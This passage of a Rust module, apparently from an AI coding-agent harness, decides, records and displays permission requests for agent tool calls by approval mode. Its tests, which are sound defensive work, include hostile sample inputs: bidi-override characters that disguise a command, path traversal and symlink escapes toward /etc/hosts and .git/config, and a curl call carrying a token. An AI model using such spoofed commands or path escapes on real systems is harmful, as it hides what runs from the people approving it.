//! A permission request lives beside the turn that asked it. The adapter never
//! receives a path to these records. Only the controller writes owner choices,
//! and only the wrapper answers its original SDK request.
use super::{ApprovalMode, HarnessError, Result, wrapper};
use crate::{
    controller::{private_dir, write_json},
    secrets::Scrubber,
    shows::{STACKED_MARKS, is_hidden},
};
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value};
use std::{
    collections::BTreeSet,
    fmt::Write,
    path::{Component, Path, PathBuf},
    sync::LazyLock,
};

const MAX_REQUESTS: usize = 32;
const MAX_RECORD_BYTES: usize = 256 * 1024;
const MAX_POLICY_BYTES: usize = 1024 * 1024;
pub(super) const MAX_GRANTS: usize = 64;
pub(super) const MAX_GRANT_BYTES: usize = 512 * 1024;
const MAX_TITLE: usize = 256;
const MAX_COMMAND: usize = 8 * 1024;
const MAX_PATHS: usize = 64;
const MAX_PATH: usize = 1024;
const MAX_CHANGES: usize = 4;
const MAX_CHANGE_TEXT: usize = 2 * 1024;
pub(super) const POLICY_FILE: &str = "permission-policy.json";
const PATH_GRANT_KINDS: [&str; 3] = ["edit", "delete", "move"];
const KNOWN_KINDS: [&str; 10] = [
    "read",
    "edit",
    "delete",
    "move",
    "search",
    "execute",
    "think",
    "fetch",
    "switch_mode",
    "other",
];
const READ_KINDS: [&str; 3] = ["read", "search", "think"];
const CHANGE_KINDS: [&str; 3] = ["edit", "delete", "move"];
const PATH_KEYS: [&str; 6] = [
    "path",
    "filePath",
    "file_path",
    "destination",
    "new_path",
    "newPath",
];
const EXECUTE_KEYS: [&str; 9] = [
    "command",
    "cwd",
    "args",
    "env",
    "stdin",
    "input",
    "description",
    "timeout",
    "run_in_background",
];
const CHANGE_KEYS: [&str; 20] = [
    "path",
    "filePath",
    "file_path",
    "destination",
    "new_path",
    "newPath",
    "paths",
    "old_string",
    "new_string",
    "content",
    "replace_all",
    "old_text",
    "new_text",
    "oldText",
    "newText",
    "edits",
    "text",
    "description",
    "timeout",
    "run_in_background",
];

static MARK: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^\p{M}$").expect("the mark pattern compiles"));

#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum PermissionKind {
    AllowOnce,
    RejectOnce,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct PermissionOption {
    pub index: usize,
    pub kind: PermissionKind,
    pub label: String,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(deny_unknown_fields)]
pub struct FileChange {
    pub path: String,
    pub old_text: Option<String>,
    pub new_text: Option<String>,
    pub is_cut: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct PermissionRequest {
    pub id: String,
    pub turn_id: String,
    pub title: String,
    pub tool_kind: String,
    pub command: Option<String>,
    pub folder: String,
    pub paths: Vec<String>,
    pub paths_unknown: bool,
    pub changes: Vec<FileChange>,
    pub is_whole: bool,
    pub has_hidden_characters: bool,
    pub is_outside_sandbox: bool,
    #[serde(default)]
    pub grant: Vec<String>,
    pub options: Vec<PermissionOption>,
    pub created_at_ms: i64,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(deny_unknown_fields)]
pub struct PermissionDecision {
    /// None means cancel, not allow. The index refers to this request only.
    pub option_index: Option<usize>,
}

#[derive(Debug, Clone, Copy, Default, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum DecisionScope {
    #[default]
    Once,
    Chat,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
#[serde(deny_unknown_fields)]
pub struct ChatPermissions {
    pub mode: ApprovalMode,
    pub allowed_in_chat: BTreeSet<String>,
}

#[derive(Debug, Serialize)]
pub struct PermissionCard {
    pub chat_id: String,
    pub can_allow_in_chat: bool,
    #[serde(flatten)]
    pub request: PermissionRequest,
}

impl PermissionCard {
    pub(super) fn new(chat_id: String, request: PermissionRequest) -> Self {
        Self {
            can_allow_in_chat: request.is_whole && !request.grant.is_empty(),
            chat_id,
            request,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum Disposition {
    Allow,
    Ask,
    Decline,
}

#[derive(Debug)]
pub(super) struct Described {
    pub title: String,
    pub tool_kind: String,
    pub command: Option<String>,
    pub folder: String,
    pub paths: Vec<String>,
    pub paths_unknown: bool,
    pub changes: Vec<FileChange>,
    pub is_whole: bool,
    pub has_hidden_characters: bool,
    pub stays_in_folder: bool,
    pub reads_outside: bool,
    pub grant: Vec<String>,
}

pub(super) fn disposition(
    policy: &ChatPermissions,
    may_change: bool,
    described: &Described,
) -> Disposition {
    let kind = described.tool_kind.as_str();
    if READ_KINDS.contains(&kind) && !described.reads_outside {
        return Disposition::Allow;
    }
    if !may_change {
        return Disposition::Decline;
    }
    if kind == "switch_mode" {
        return Disposition::Ask;
    }
    let is_allowed_ahead = described.is_whole
        && !described.grant.is_empty()
        && described
            .grant
            .iter()
            .all(|key| policy.allowed_in_chat.contains(key));
    match policy.mode {
        ApprovalMode::FullAccess => Disposition::Allow,
        _ if is_allowed_ahead => Disposition::Allow,
        ApprovalMode::AutoAcceptEdits
            if described.is_whole && CHANGE_KINDS.contains(&kind) && described.stays_in_folder =>
        {
            Disposition::Allow
        }
        _ => Disposition::Ask,
    }
}

fn shown(text: &str, limit: usize, hidden: &mut bool) -> Option<String> {
    let stacked = STACKED_MARKS.is_match(text);
    let is_escaped = |character: char| {
        let mut buffer = [0; 4];
        (is_hidden(character) && !matches!(character, '\n' | '\t'))
            || (stacked && MARK.is_match(character.encode_utf8(&mut buffer)))
    };
    let has_escapes = text.chars().any(is_escaped);
    let mut out = String::new();
    for character in text.chars() {
        if is_escaped(character) {
            let _ = write!(out, "\\u{{{:04x}}}", u32::from(character));
        } else if has_escapes && character == '\\' {
            out.push_str("\\\\");
        } else {
            out.push(character);
        }
        if out.len() > limit {
            return None;
        }
    }
    *hidden |= has_escapes;
    Some(out)
}

fn shell_word(word: &str) -> String {
    let is_bare = !word.is_empty()
        && word
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "-_./=:,+@%".contains(c));
    if is_bare {
        word.to_owned()
    } else {
        format!("'{}'", word.replace('\'', r"'\''"))
    }
}

fn shell_words(words: &[Value]) -> Option<String> {
    let mut line = Vec::new();
    for word in words {
        line.push(shell_word(word.as_str()?));
    }
    (!line.is_empty()).then(|| line.join(" "))
}

fn present<'a>(input: Option<&'a Map<String, Value>>, key: &str) -> Option<&'a Value> {
    input?.get(key).filter(|value| !value.is_null())
}

/// Everything in the request that changes what runs, as one line a shell
/// would read: environment, the command, its arguments and what it is fed.
fn execute_line(input: &Map<String, Value>) -> Option<String> {
    let mut line = String::new();
    if let Some(env) = present(Some(input), "env") {
        let env = env.as_object()?;
        let mut names: Vec<&String> = env.keys().collect();
        names.sort();
        for name in names {
            let is_name = name.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_')
                && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
            if !is_name {
                return None;
            }
            let _ = write!(line, "{name}={} ", shell_word(env[name].as_str()?));
        }
    }
    match present(Some(input), "command")? {
        Value::String(command) => line.push_str(command),
        Value::Array(words) => line.push_str(&shell_words(words)?),
        _ => return None,
    }
    if let Some(args) = present(Some(input), "args") {
        for word in args.as_array()? {
            line.push(' ');
            line.push_str(&shell_word(word.as_str()?));
        }
    }
    for key in ["stdin", "input"] {
        if let Some(text) = present(Some(input), key) {
            let _ = write!(line, "\n--- {key} ---\n{}", text.as_str()?);
        }
    }
    (!line.trim().is_empty()).then_some(line)
}

fn input_json(input: &Map<String, Value>) -> Option<String> {
    let kept: Map<String, Value> = input
        .iter()
        .filter(|(_, value)| !value.is_null())
        .map(|(key, value)| (key.clone(), value.clone()))
        .collect();
    (!kept.is_empty()).then(|| Value::Object(kept).to_string())
}

fn checkable(value: &Value, folder: &Path) -> Option<PathBuf> {
    let path = value.as_str()?;
    if path.trim().is_empty() || path.contains('\0') {
        return None;
    }
    let candidate = Path::new(path);
    if candidate.is_absolute() {
        return Some(candidate.to_owned());
    }
    let has_scheme = path.split_once(':').is_some_and(|(scheme, _)| {
        scheme.starts_with(|c: char| c.is_ascii_alphabetic())
            && scheme
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "+.-".contains(c))
    });
    if path.starts_with('~') || has_scheme || path.contains('\\') {
        return None;
    }
    Some(folder.join(candidate))
}

fn resolve_inside(path: &Path, folder: &Path, may_enter_git: bool) -> Option<PathBuf> {
    if path
        .components()
        .any(|part| matches!(part, Component::ParentDir))
    {
        return None;
    }
    let folder = folder.canonicalize().ok()?;
    let mut existing = path;
    let mut missing = Vec::new();
    let resolved = loop {
        match existing.canonicalize() {
            Ok(real) => break real,
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                if existing.symlink_metadata().is_ok() {
                    return None;
                }
                let (Some(parent), Some(name)) = (existing.parent(), existing.file_name()) else {
                    return None;
                };
                missing.push(name.to_owned());
                existing = parent;
            }
            Err(_) => return None,
        }
    };
    let resolved = missing
        .iter()
        .rev()
        .fold(resolved, |path, name| path.join(name));
    (resolved.starts_with(&folder) && (may_enter_git || !resolved.starts_with(folder.join(".git"))))
        .then_some(resolved)
}

struct Reader<'a> {
    scrubber: &'a Scrubber,
    is_hidden: bool,
    is_redacted: bool,
}

impl Reader<'_> {
    fn show(&mut self, text: &str, limit: usize) -> Option<String> {
        let scrubbed = self.scrubber.scrub(text);
        self.is_redacted |= scrubbed != text;
        shown(&scrubbed, limit, &mut self.is_hidden)
    }

    fn cut(&mut self, value: Option<&str>, is_cut: &mut bool) -> Option<String> {
        let text = value?;
        let mut end = text.len().min(MAX_CHANGE_TEXT);
        while !text.is_char_boundary(end) {
            end -= 1;
        }
        *is_cut |= end < text.len();
        self.show(&text[..end], MAX_CHANGE_TEXT * 10)
    }
}

pub(super) fn describe(tool: &Value, chat_folder: &Path, scrubber: &Scrubber) -> Option<Described> {
    let title: String =
        crate::owner_cards::card_words(&scrubber.scrub(tool.get("title")?.as_str()?))
            .chars()
            .take(MAX_TITLE)
            .collect();
    if title.trim().is_empty() {
        return None;
    }
    let declared = tool
        .get("kind")
        .and_then(Value::as_str)
        .filter(|kind| KNOWN_KINDS.contains(kind))
        .unwrap_or("other");
    let input = tool.get("rawInput").and_then(Value::as_object);
    let mut reader = Reader {
        scrubber,
        is_hidden: false,
        is_redacted: false,
    };
    let mut is_whole = true;
    let folder = match present(input, "cwd") {
        None => Some(chat_folder.to_owned()),
        Some(value) => checkable(value, chat_folder),
    };
    let folder = match folder.and_then(|folder| reader.show(&folder.to_string_lossy(), MAX_PATH)) {
        Some(folder) => folder,
        None => {
            is_whole = false;
            String::new()
        }
    };
    let mut paths: Vec<PathBuf> = Vec::new();
    let mut paths_unknown = false;
    let mut name = |value: Option<&Value>, paths_unknown: &mut bool| match value
        .and_then(|value| checkable(value, chat_folder))
    {
        Some(path) if !paths.contains(&path) => paths.push(path),
        Some(_) => {}
        None => *paths_unknown = true,
    };
    match tool.get("locations") {
        None | Some(Value::Null) => {}
        Some(Value::Array(locations)) => {
            for location in locations {
                name(location.get("path"), &mut paths_unknown);
            }
        }
        Some(_) => paths_unknown = true,
    }
    let mut changes = Vec::new();
    let mut is_omitted = false;
    match tool.get("content") {
        None | Some(Value::Null) => {}
        Some(Value::Array(items)) => {
            for item in items {
                match item.get("type").and_then(Value::as_str) {
                    Some("content" | "terminal") => {}
                    Some("diff") => {
                        name(item.get("path"), &mut paths_unknown);
                        let mut is_cut = false;
                        let change = FileChange {
                            path: item
                                .get("path")
                                .and_then(Value::as_str)
                                .and_then(|path| reader.show(path, MAX_PATH))
                                .unwrap_or_default(),
                            old_text: reader
                                .cut(item.get("oldText").and_then(Value::as_str), &mut is_cut),
                            new_text: reader
                                .cut(item.get("newText").and_then(Value::as_str), &mut is_cut),
                            is_cut,
                        };
                        if changes.len() < MAX_CHANGES {
                            changes.push(change);
                        } else {
                            is_omitted = true;
                        }
                    }
                    _ => paths_unknown = true,
                }
            }
        }
        Some(_) => paths_unknown = true,
    }
    for key in PATH_KEYS {
        if present(input, key).is_some() {
            name(present(input, key), &mut paths_unknown);
        }
    }
    match present(input, "paths") {
        None => {}
        Some(Value::Array(listed)) => {
            for path in listed {
                name(Some(path), &mut paths_unknown);
            }
        }
        Some(_) => paths_unknown = true,
    }
    if paths.len() > MAX_PATHS {
        paths_unknown = true;
        paths.truncate(MAX_PATHS);
    }

    let tool_kind = if present(input, "command").is_some() {
        "execute"
    } else if READ_KINDS.contains(&declared) && !changes.is_empty() {
        "other"
    } else {
        declared
    };
    let reads_outside = READ_KINDS.contains(&tool_kind)
        && (paths_unknown
            || paths
                .iter()
                .any(|path| resolve_inside(path, chat_folder, true).is_none()));
    let is_change = CHANGE_KINDS.contains(&tool_kind);
    let accepted: Option<&[&str]> = match tool_kind {
        "execute" => Some(&EXECUTE_KEYS),
        _ if is_change => Some(&CHANGE_KEYS),
        _ => None,
    };
    if let (Some(input), Some(accepted)) = (input, accepted) {
        is_whole &= input
            .iter()
            .all(|(key, value)| value.is_null() || accepted.contains(&key.as_str()));
    }
    let command = match (tool_kind, input) {
        ("execute", Some(input)) => {
            let line = execute_line(input).and_then(|line| reader.show(&line, MAX_COMMAND));
            is_whole &= line.is_some();
            line
        }
        ("execute", None) => {
            is_whole = false;
            None
        }
        (kind, Some(input)) if !is_change && !READ_KINDS.contains(&kind) => {
            let json = input_json(input);
            let line = json
                .as_deref()
                .and_then(|json| reader.show(json, MAX_COMMAND));
            is_whole &= json.is_none() || line.is_some();
            line
        }
        _ => None,
    };
    let resolved: Option<Vec<PathBuf>> = paths
        .iter()
        .map(|path| resolve_inside(path, chat_folder, false))
        .collect();
    let mut shown_paths = Vec::new();
    for path in &paths {
        match reader.show(&path.to_string_lossy(), MAX_PATH) {
            Some(path) => shown_paths.push(path),
            None => paths_unknown = true,
        }
    }
    let is_cut = changes.iter().any(|change| change.is_cut);
    let lacks_diff = tool_kind == "edit" && changes.is_empty();
    let lacks_path = is_change && paths.is_empty();
    is_whole &= !reader.is_redacted
        && !reader.is_hidden
        && !paths_unknown
        && !is_omitted
        && !is_cut
        && !lacks_diff
        && !lacks_path;
    let stays_in_folder = !paths_unknown && !paths.is_empty() && resolved.is_some();
    let grant = match (&command, &resolved) {
        _ if !is_whole => Vec::new(),
        (Some(command), _) if tool_kind == "execute" => {
            vec![format!("execute\0{folder}\0{command}")]
        }
        (_, Some(resolved)) if stays_in_folder && PATH_GRANT_KINDS.contains(&tool_kind) => resolved
            .iter()
            .map(|path| format!("{tool_kind}\0{}", path.to_string_lossy()))
            .collect(),
        _ => Vec::new(),
    };
    Some(Described {
        title,
        tool_kind: tool_kind.to_owned(),
        command,
        folder,
        paths: shown_paths,
        paths_unknown,
        changes,
        is_whole,
        has_hidden_characters: reader.is_hidden,
        stays_in_folder,
        reads_outside,
        grant,
    })
}

pub(super) const POLICY_UNREADABLE: &str =
    "This chat's permission mode could not be read, so every request asks.";

pub(super) fn policy(directory: &Path) -> (ChatPermissions, Option<&'static str>) {
    match wrapper::read_private(&directory.join(POLICY_FILE), MAX_POLICY_BYTES) {
        Ok(policy) => (policy, None),
        Err(_) => (ChatPermissions::default(), Some(POLICY_UNREADABLE)),
    }
}

pub(super) fn write_policy(directory: &Path, policy: &ChatPermissions) -> Result<()> {
    write_json(&directory.join(POLICY_FILE), policy)?;
    Ok(())
}

fn invalid(message: &str) -> HarnessError {
    HarnessError::Invalid(message.into())
}

fn path(directory: &Path, id: &str, suffix: &str) -> Result<PathBuf> {
    let uuid = uuid::Uuid::parse_str(id).map_err(|_| invalid("invalid permission request ID"))?;
    if uuid.to_string() != id {
        return Err(invalid("noncanonical permission request ID"));
    }
    Ok(directory
        .join("permissions")
        .join(format!("{id}.{suffix}.json")))
}

pub(super) fn request(directory: &Path, turn_id: &str, id: &str) -> Result<PermissionRequest> {
    let request: PermissionRequest =
        wrapper::read_private(&path(directory, id, "request")?, MAX_RECORD_BYTES)?;
    if request.id != id || request.turn_id != turn_id || request.options.len() > 16 {
        return Err(invalid(
            "permission request identity or option budget mismatch",
        ));
    }
    Ok(request)
}

pub(super) fn create(directory: &Path, request: &PermissionRequest) -> Result<()> {
    let root = directory.join("permissions");
    private_dir(&root)?;
    let count = std::fs::read_dir(&root)?
        .filter_map(std::result::Result::ok)
        .filter(|entry| {
            entry
                .file_name()
                .to_string_lossy()
                .ends_with(".request.json")
        })
        .take(MAX_REQUESTS)
        .count();
    if count >= MAX_REQUESTS {
        return Err(invalid("ACP permission request budget exhausted"));
    }
    let destination = path(directory, &request.id, "request")?;
    if destination.exists() || request.options.is_empty() || request.options.len() > 16 {
        return Err(invalid("duplicate or invalid ACP permission request"));
    }
    write_json(&destination, request)?;
    Ok(())
}

pub(super) fn decision(directory: &Path, id: &str) -> Result<Option<PermissionDecision>> {
    let file = path(directory, id, "decision")?;
    if !file.exists() {
        return Ok(None);
    }
    Ok(Some(wrapper::read_private(&file, MAX_RECORD_BYTES)?))
}

pub(super) fn close(directory: &Path, id: &str) -> Result<()> {
    write_json(&path(directory, id, "closed")?, &true)?;
    Ok(())
}

fn is_closed(directory: &Path, id: &str) -> Result<bool> {
    Ok(path(directory, id, "closed")?.exists() || directory.join("result.json").exists())
}

pub(super) fn pending(directory: &Path, turn_id: &str) -> Result<Vec<PermissionRequest>> {
    let root = directory.join("permissions");
    if !root.exists() || directory.join("result.json").exists() {
        return Ok(Vec::new());
    }
    let mut requests = Vec::new();
    for entry in std::fs::read_dir(root)? {
        let name = entry?.file_name();
        let Some(id) = name.to_str().and_then(|s| s.strip_suffix(".request.json")) else {
            continue;
        };
        if requests.len() >= MAX_REQUESTS {
            break;
        }
        let request = request(directory, turn_id, id)?;
        if !is_closed(directory, id)? && decision(directory, id)?.is_none() {
            requests.push(request);
        }
    }
    requests.sort_by_key(|request| request.created_at_ms);
    Ok(requests)
}

#[cfg(test)]
pub(super) fn answer(
    directory: &Path,
    turn_id: &str,
    id: &str,
    choice: PermissionDecision,
    active: bool,
) -> Result<PermissionDecision> {
    match check(directory, turn_id, id, &choice, active)? {
        Some(existing) => Ok(existing),
        None => write(directory, id, choice),
    }
}

/// Called under the controller's serialized ChatService operation lock.
/// An identical retry is harmless; a competing choice never replaces it.
pub(super) fn check(
    directory: &Path,
    turn_id: &str,
    id: &str,
    choice: &PermissionDecision,
    active: bool,
) -> Result<Option<PermissionDecision>> {
    let request = request(directory, turn_id, id)?;
    if let Some(existing) = decision(directory, id)? {
        if existing == *choice {
            return Ok(Some(existing));
        }
        return Err(HarnessError::Conflict(
            "a different permission decision was recorded".into(),
        ));
    }
    if !active || is_closed(directory, id)? {
        return Err(HarnessError::Conflict(
            "permission request is no longer active".into(),
        ));
    }
    let chosen = choice.option_index.map(|index| {
        request
            .options
            .iter()
            .find(|option| option.index == index)
            .map(|option| option.kind)
    });
    match chosen {
        Some(None) => Err(invalid(
            "permission choice is not an offered single-use option",
        )),
        Some(Some(PermissionKind::AllowOnce)) if !request.is_whole => Err(invalid(
            "this request could not be shown whole, so it can only be declined",
        )),
        _ => Ok(None),
    }
}

pub(super) fn write(
    directory: &Path,
    id: &str,
    choice: PermissionDecision,
) -> Result<PermissionDecision> {
    write_json(&path(directory, id, "decision")?, &choice)?;
    Ok(choice)
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn record(id: &str, is_whole: bool) -> PermissionRequest {
        PermissionRequest {
            id: id.into(),
            turn_id: "turn".into(),
            title: "Run tests".into(),
            tool_kind: "execute".into(),
            command: Some("cargo test".into()),
            folder: "/work".into(),
            paths: Vec::new(),
            paths_unknown: false,
            changes: Vec::new(),
            is_whole,
            has_hidden_characters: false,
            is_outside_sandbox: false,
            grant: Vec::new(),
            options: vec![
                PermissionOption {
                    index: 0,
                    kind: PermissionKind::RejectOnce,
                    label: "Reject".into(),
                },
                PermissionOption {
                    index: 1,
                    kind: PermissionKind::AllowOnce,
                    label: "Allow once".into(),
                },
            ],
            created_at_ms: crate::state::now_ms(),
        }
    }

    fn fixture(is_whole: bool) -> (tempfile::TempDir, PermissionRequest) {
        let root = tempfile::tempdir().unwrap();
        let request = record(&uuid::Uuid::new_v4().to_string(), is_whole);
        create(root.path(), &request).unwrap();
        (root, request)
    }

    fn described(tool: Value, folder: &Path) -> Described {
        describe(&tool, folder, &Scrubber::default()).unwrap()
    }

    fn allow(index: usize) -> PermissionDecision {
        PermissionDecision {
            option_index: Some(index),
        }
    }

    #[test]
    fn choices_are_durable_turn_bound_and_immutable() {
        let (root, request) = fixture(true);
        let choice = allow(1);
        assert_eq!(pending(root.path(), "turn").unwrap().len(), 1);
        assert!(answer(root.path(), "wrong", &request.id, choice.clone(), true).is_err());
        assert!(answer(root.path(), "turn", &request.id, allow(7), true).is_err());
        assert_eq!(
            answer(root.path(), "turn", &request.id, choice.clone(), true).unwrap(),
            choice
        );
        assert_eq!(
            decision(root.path(), &request.id).unwrap(),
            Some(choice.clone())
        );
        assert!(pending(root.path(), "turn").unwrap().is_empty());
        assert_eq!(
            answer(root.path(), "turn", &request.id, choice.clone(), false).unwrap(),
            choice
        );
        assert!(
            answer(
                root.path(),
                "turn",
                &request.id,
                PermissionDecision { option_index: None },
                true,
            )
            .is_err()
        );
    }

    #[test]
    fn a_request_waits_until_its_turn_ends_however_long_that_takes() {
        let (root, mut request) = fixture(true);
        request.created_at_ms -= 24 * 60 * 60 * 1000;
        write_json(
            &path(root.path(), &request.id, "request").unwrap(),
            &request,
        )
        .unwrap();
        let after_a_day = pending(root.path(), "turn").unwrap();

        write_json(&root.path().join("result.json"), &true).unwrap();
        let after_the_turn = pending(root.path(), "turn").unwrap();
        let answered_after = answer(root.path(), "turn", &request.id, allow(1), true);

        assert_eq!(after_a_day.len(), 1);
        assert!(after_the_turn.is_empty());
        assert!(answered_after.is_err());
    }

    #[test]
    fn closed_or_inactive_request_cannot_be_approved() {
        let (root, request) = fixture(true);
        assert!(answer(root.path(), "turn", &request.id, allow(1), false).is_err());
        close(root.path(), &request.id).unwrap();
        assert!(pending(root.path(), "turn").unwrap().is_empty());
        assert!(answer(root.path(), "turn", &request.id, allow(1), true).is_err());
    }

    #[test]
    fn a_request_not_shown_whole_can_only_be_declined() {
        let (root, request) = fixture(false);

        let allowed = answer(root.path(), "turn", &request.id, allow(1), true);
        let declined = answer(root.path(), "turn", &request.id, allow(0), true);

        assert!(allowed.is_err());
        assert_eq!(declined.unwrap(), allow(0));
    }

    #[test]
    fn a_request_keeps_the_exact_command_paths_and_folder() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();

        let command = described(
            json!({"title": "Run the tests", "kind": "execute",
                   "rawInput": {"command": "cargo test --locked", "cwd": "crates/core"}}),
            folder,
        );
        let words = described(
            json!({"title": "Run", "kind": "execute",
                   "rawInput": {"command": ["bash", "-lc", "echo 'hi there'"]}}),
            folder,
        );
        let edit = described(
            json!({"title": "Write the form", "kind": "edit",
                   "locations": [{"path": "src/form.rs"}],
                   "content": [{"type": "diff", "path": folder.join("src/form.rs"),
                                "oldText": "a", "newText": "b"}]}),
            folder,
        );

        assert_eq!(command.command.as_deref(), Some("cargo test --locked"));
        assert_eq!(command.folder, folder.join("crates/core").to_string_lossy());
        assert!(command.is_whole && command.paths.is_empty());
        assert_eq!(
            words.command.as_deref(),
            Some(r#"bash -lc 'echo '\''hi there'\'''"#)
        );
        assert_eq!(words.folder, folder.to_string_lossy());
        assert_eq!(
            edit.paths,
            [folder.join("src/form.rs").to_string_lossy().into_owned()]
        );
        assert_eq!(edit.changes[0].old_text.as_deref(), Some("a"));
        assert_eq!(edit.changes[0].new_text.as_deref(), Some("b"));
        assert!(edit.stays_in_folder && !edit.paths_unknown);
    }

    #[test]
    fn a_card_never_hides_what_will_run() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();
        let scrubber =
            Scrubber::new(&[
                crate::secrets::SecretValue::new("private-test-token".into()).unwrap(),
            ]);

        let reversed = described(
            json!({"title": "Run", "kind": "execute",
                   "rawInput": {"command": "echo safe\u{202e}fr- mr\u{2066}"}}),
            folder,
        );
        let imitation = described(
            json!({"title": "Run", "kind": "execute",
                   "rawInput": {"command": r"echo safe\u{202e}fr- mr\u{2066}"}}),
            folder,
        );
        let escaped_slash = described(
            json!({"title": "Run", "kind": "execute",
                   "rawInput": {"command": "echo a\\b\u{200b}"}}),
            folder,
        );
        let long = described(
            json!({"title": "Run", "kind": "execute",
                   "rawInput": {"command": "x".repeat(MAX_COMMAND + 1)}}),
            folder,
        );
        let odd = described(
            json!({"title": "Run", "kind": "execute", "rawInput": {"command": {"argv": 1}}}),
            folder,
        );
        let secret = describe(
            &json!({"title": "Run private-test-token", "kind": "execute",
                    "rawInput": {"command": "curl -H private-test-token"}}),
            folder,
            &scrubber,
        )
        .unwrap();
        let unknown_kind = described(json!({"title": "Run", "kind": "teleport"}), folder);
        let unnamed_command = described(json!({"title": "ls", "kind": "execute"}), folder);

        assert_eq!(
            reversed.command.as_deref(),
            Some(r"echo safe\u{202e}fr- mr\u{2066}")
        );
        assert!(reversed.has_hidden_characters && !reversed.is_whole);
        assert_eq!(
            imitation.command.as_deref(),
            Some(r"echo safe\u{202e}fr- mr\u{2066}")
        );
        assert!(!imitation.has_hidden_characters && imitation.is_whole);
        assert_eq!(escaped_slash.command.as_deref(), Some(r"echo a\\b\u{200b}"));
        assert!(!escaped_slash.is_whole && escaped_slash.grant.is_empty());
        assert!(!secret.is_whole && secret.grant.is_empty());
        assert!(!long.is_whole && long.command.is_none());
        assert!(!odd.is_whole);
        assert!(!format!("{secret:?}").contains("private-test-token"));
        assert_eq!(unknown_kind.tool_kind, "other");
        assert!(!unnamed_command.is_whole && unnamed_command.command.is_none());
        assert!(describe(&json!({"title": " ", "kind": "execute"}), folder, &scrubber).is_none());
    }

    #[test]
    fn a_change_stays_in_the_folder_only_when_every_path_is_inside() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path().join("work");
        std::fs::create_dir_all(folder.join("src")).unwrap();
        std::fs::create_dir_all(root.path().join("elsewhere")).unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(root.path().join("elsewhere"), folder.join("link")).unwrap();
        let stays = |paths: Value| {
            described(
                json!({"title": "Edit", "kind": "edit", "locations": paths}),
                &folder,
            )
            .stays_in_folder
        };

        assert!(stays(
            json!([{"path": "src/new/file.rs"}, {"path": folder.join("a.txt")}])
        ));
        assert!(!stays(json!([])));
        assert!(!stays(json!([{"path": "/etc/hosts"}])));
        assert!(!stays(json!([{"path": "src/../../outside.txt"}])));
        assert!(!stays(json!([{"path": ".git/config"}])));
        assert!(!stays(json!([{"path": "~/notes"}])));
        assert!(!stays(json!([{"path": "file:///etc/hosts"}])));
        assert!(!stays(json!([{"path": 7}])));
        #[cfg(unix)]
        assert!(!stays(json!([{"path": "link/escape.txt"}])));
    }

    #[test]
    fn the_mode_decides_which_requests_ask() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();
        let edit_of = |path: &str| {
            described(
                json!({"title": "Edit", "kind": "edit", "locations": [{"path": path}],
                       "content": [{"type": "diff", "path": path, "oldText": "a", "newText": "b"}]}),
                folder,
            )
        };
        let inside = edit_of("a.txt");
        let outside = edit_of("/etc/hosts");
        let fetch = described(
            json!({"title": "Fetch", "kind": "fetch", "rawInput": {"url": "https://example.org"}}),
            folder,
        );
        let command = described(
            json!({"title": "Run", "kind": "execute", "rawInput": {"command": "ls"}}),
            folder,
        );
        let read = described(json!({"title": "Read", "kind": "read"}), folder);
        let own_mode = described(
            json!({"title": "Stop asking", "kind": "switch_mode"}),
            folder,
        );
        let mode = |mode| ChatPermissions {
            mode,
            allowed_in_chat: BTreeSet::new(),
        };
        let supervised = mode(ApprovalMode::Supervised);
        let auto = mode(ApprovalMode::AutoAcceptEdits);
        let full = mode(ApprovalMode::FullAccess);
        let allowed_commands = ChatPermissions {
            mode: ApprovalMode::Supervised,
            allowed_in_chat: command.grant.iter().cloned().collect(),
        };

        assert_eq!(disposition(&supervised, true, &inside), Disposition::Ask);
        assert_eq!(disposition(&auto, true, &inside), Disposition::Allow);
        assert_eq!(disposition(&auto, true, &outside), Disposition::Ask);
        assert_eq!(disposition(&supervised, true, &command), Disposition::Ask);
        assert_eq!(disposition(&auto, true, &command), Disposition::Ask);
        assert_eq!(disposition(&full, true, &command), Disposition::Allow);
        assert_eq!(disposition(&full, true, &outside), Disposition::Allow);
        assert_eq!(
            disposition(&allowed_commands, true, &command),
            Disposition::Allow
        );
        assert_eq!(
            disposition(&allowed_commands, true, &inside),
            Disposition::Ask
        );
        assert_eq!(disposition(&supervised, true, &read), Disposition::Allow);
        assert!(fetch.grant.is_empty());
        assert_eq!(disposition(&auto, true, &fetch), Disposition::Ask);
        assert_eq!(disposition(&full, true, &own_mode), Disposition::Ask);
        assert_eq!(disposition(&full, false, &own_mode), Disposition::Decline);
        assert_eq!(disposition(&full, false, &command), Disposition::Decline);
        assert_eq!(disposition(&supervised, false, &read), Disposition::Allow);
    }

    #[test]
    fn a_missing_or_unreadable_policy_asks_before_everything() {
        let root = tempfile::tempdir().unwrap();
        let missing = policy(root.path());
        std::fs::write(root.path().join(POLICY_FILE), "{\"mode\":\"full_access\"").unwrap();
        let unreadable = policy(root.path());
        let too_big = {
            let operations =
                (0..3).map(|n| format!("execute\0/work\0{n}{}", "x".repeat(MAX_POLICY_BYTES)));
            std::fs::write(
                root.path().join(POLICY_FILE),
                serde_json::to_vec(&ChatPermissions {
                    mode: ApprovalMode::FullAccess,
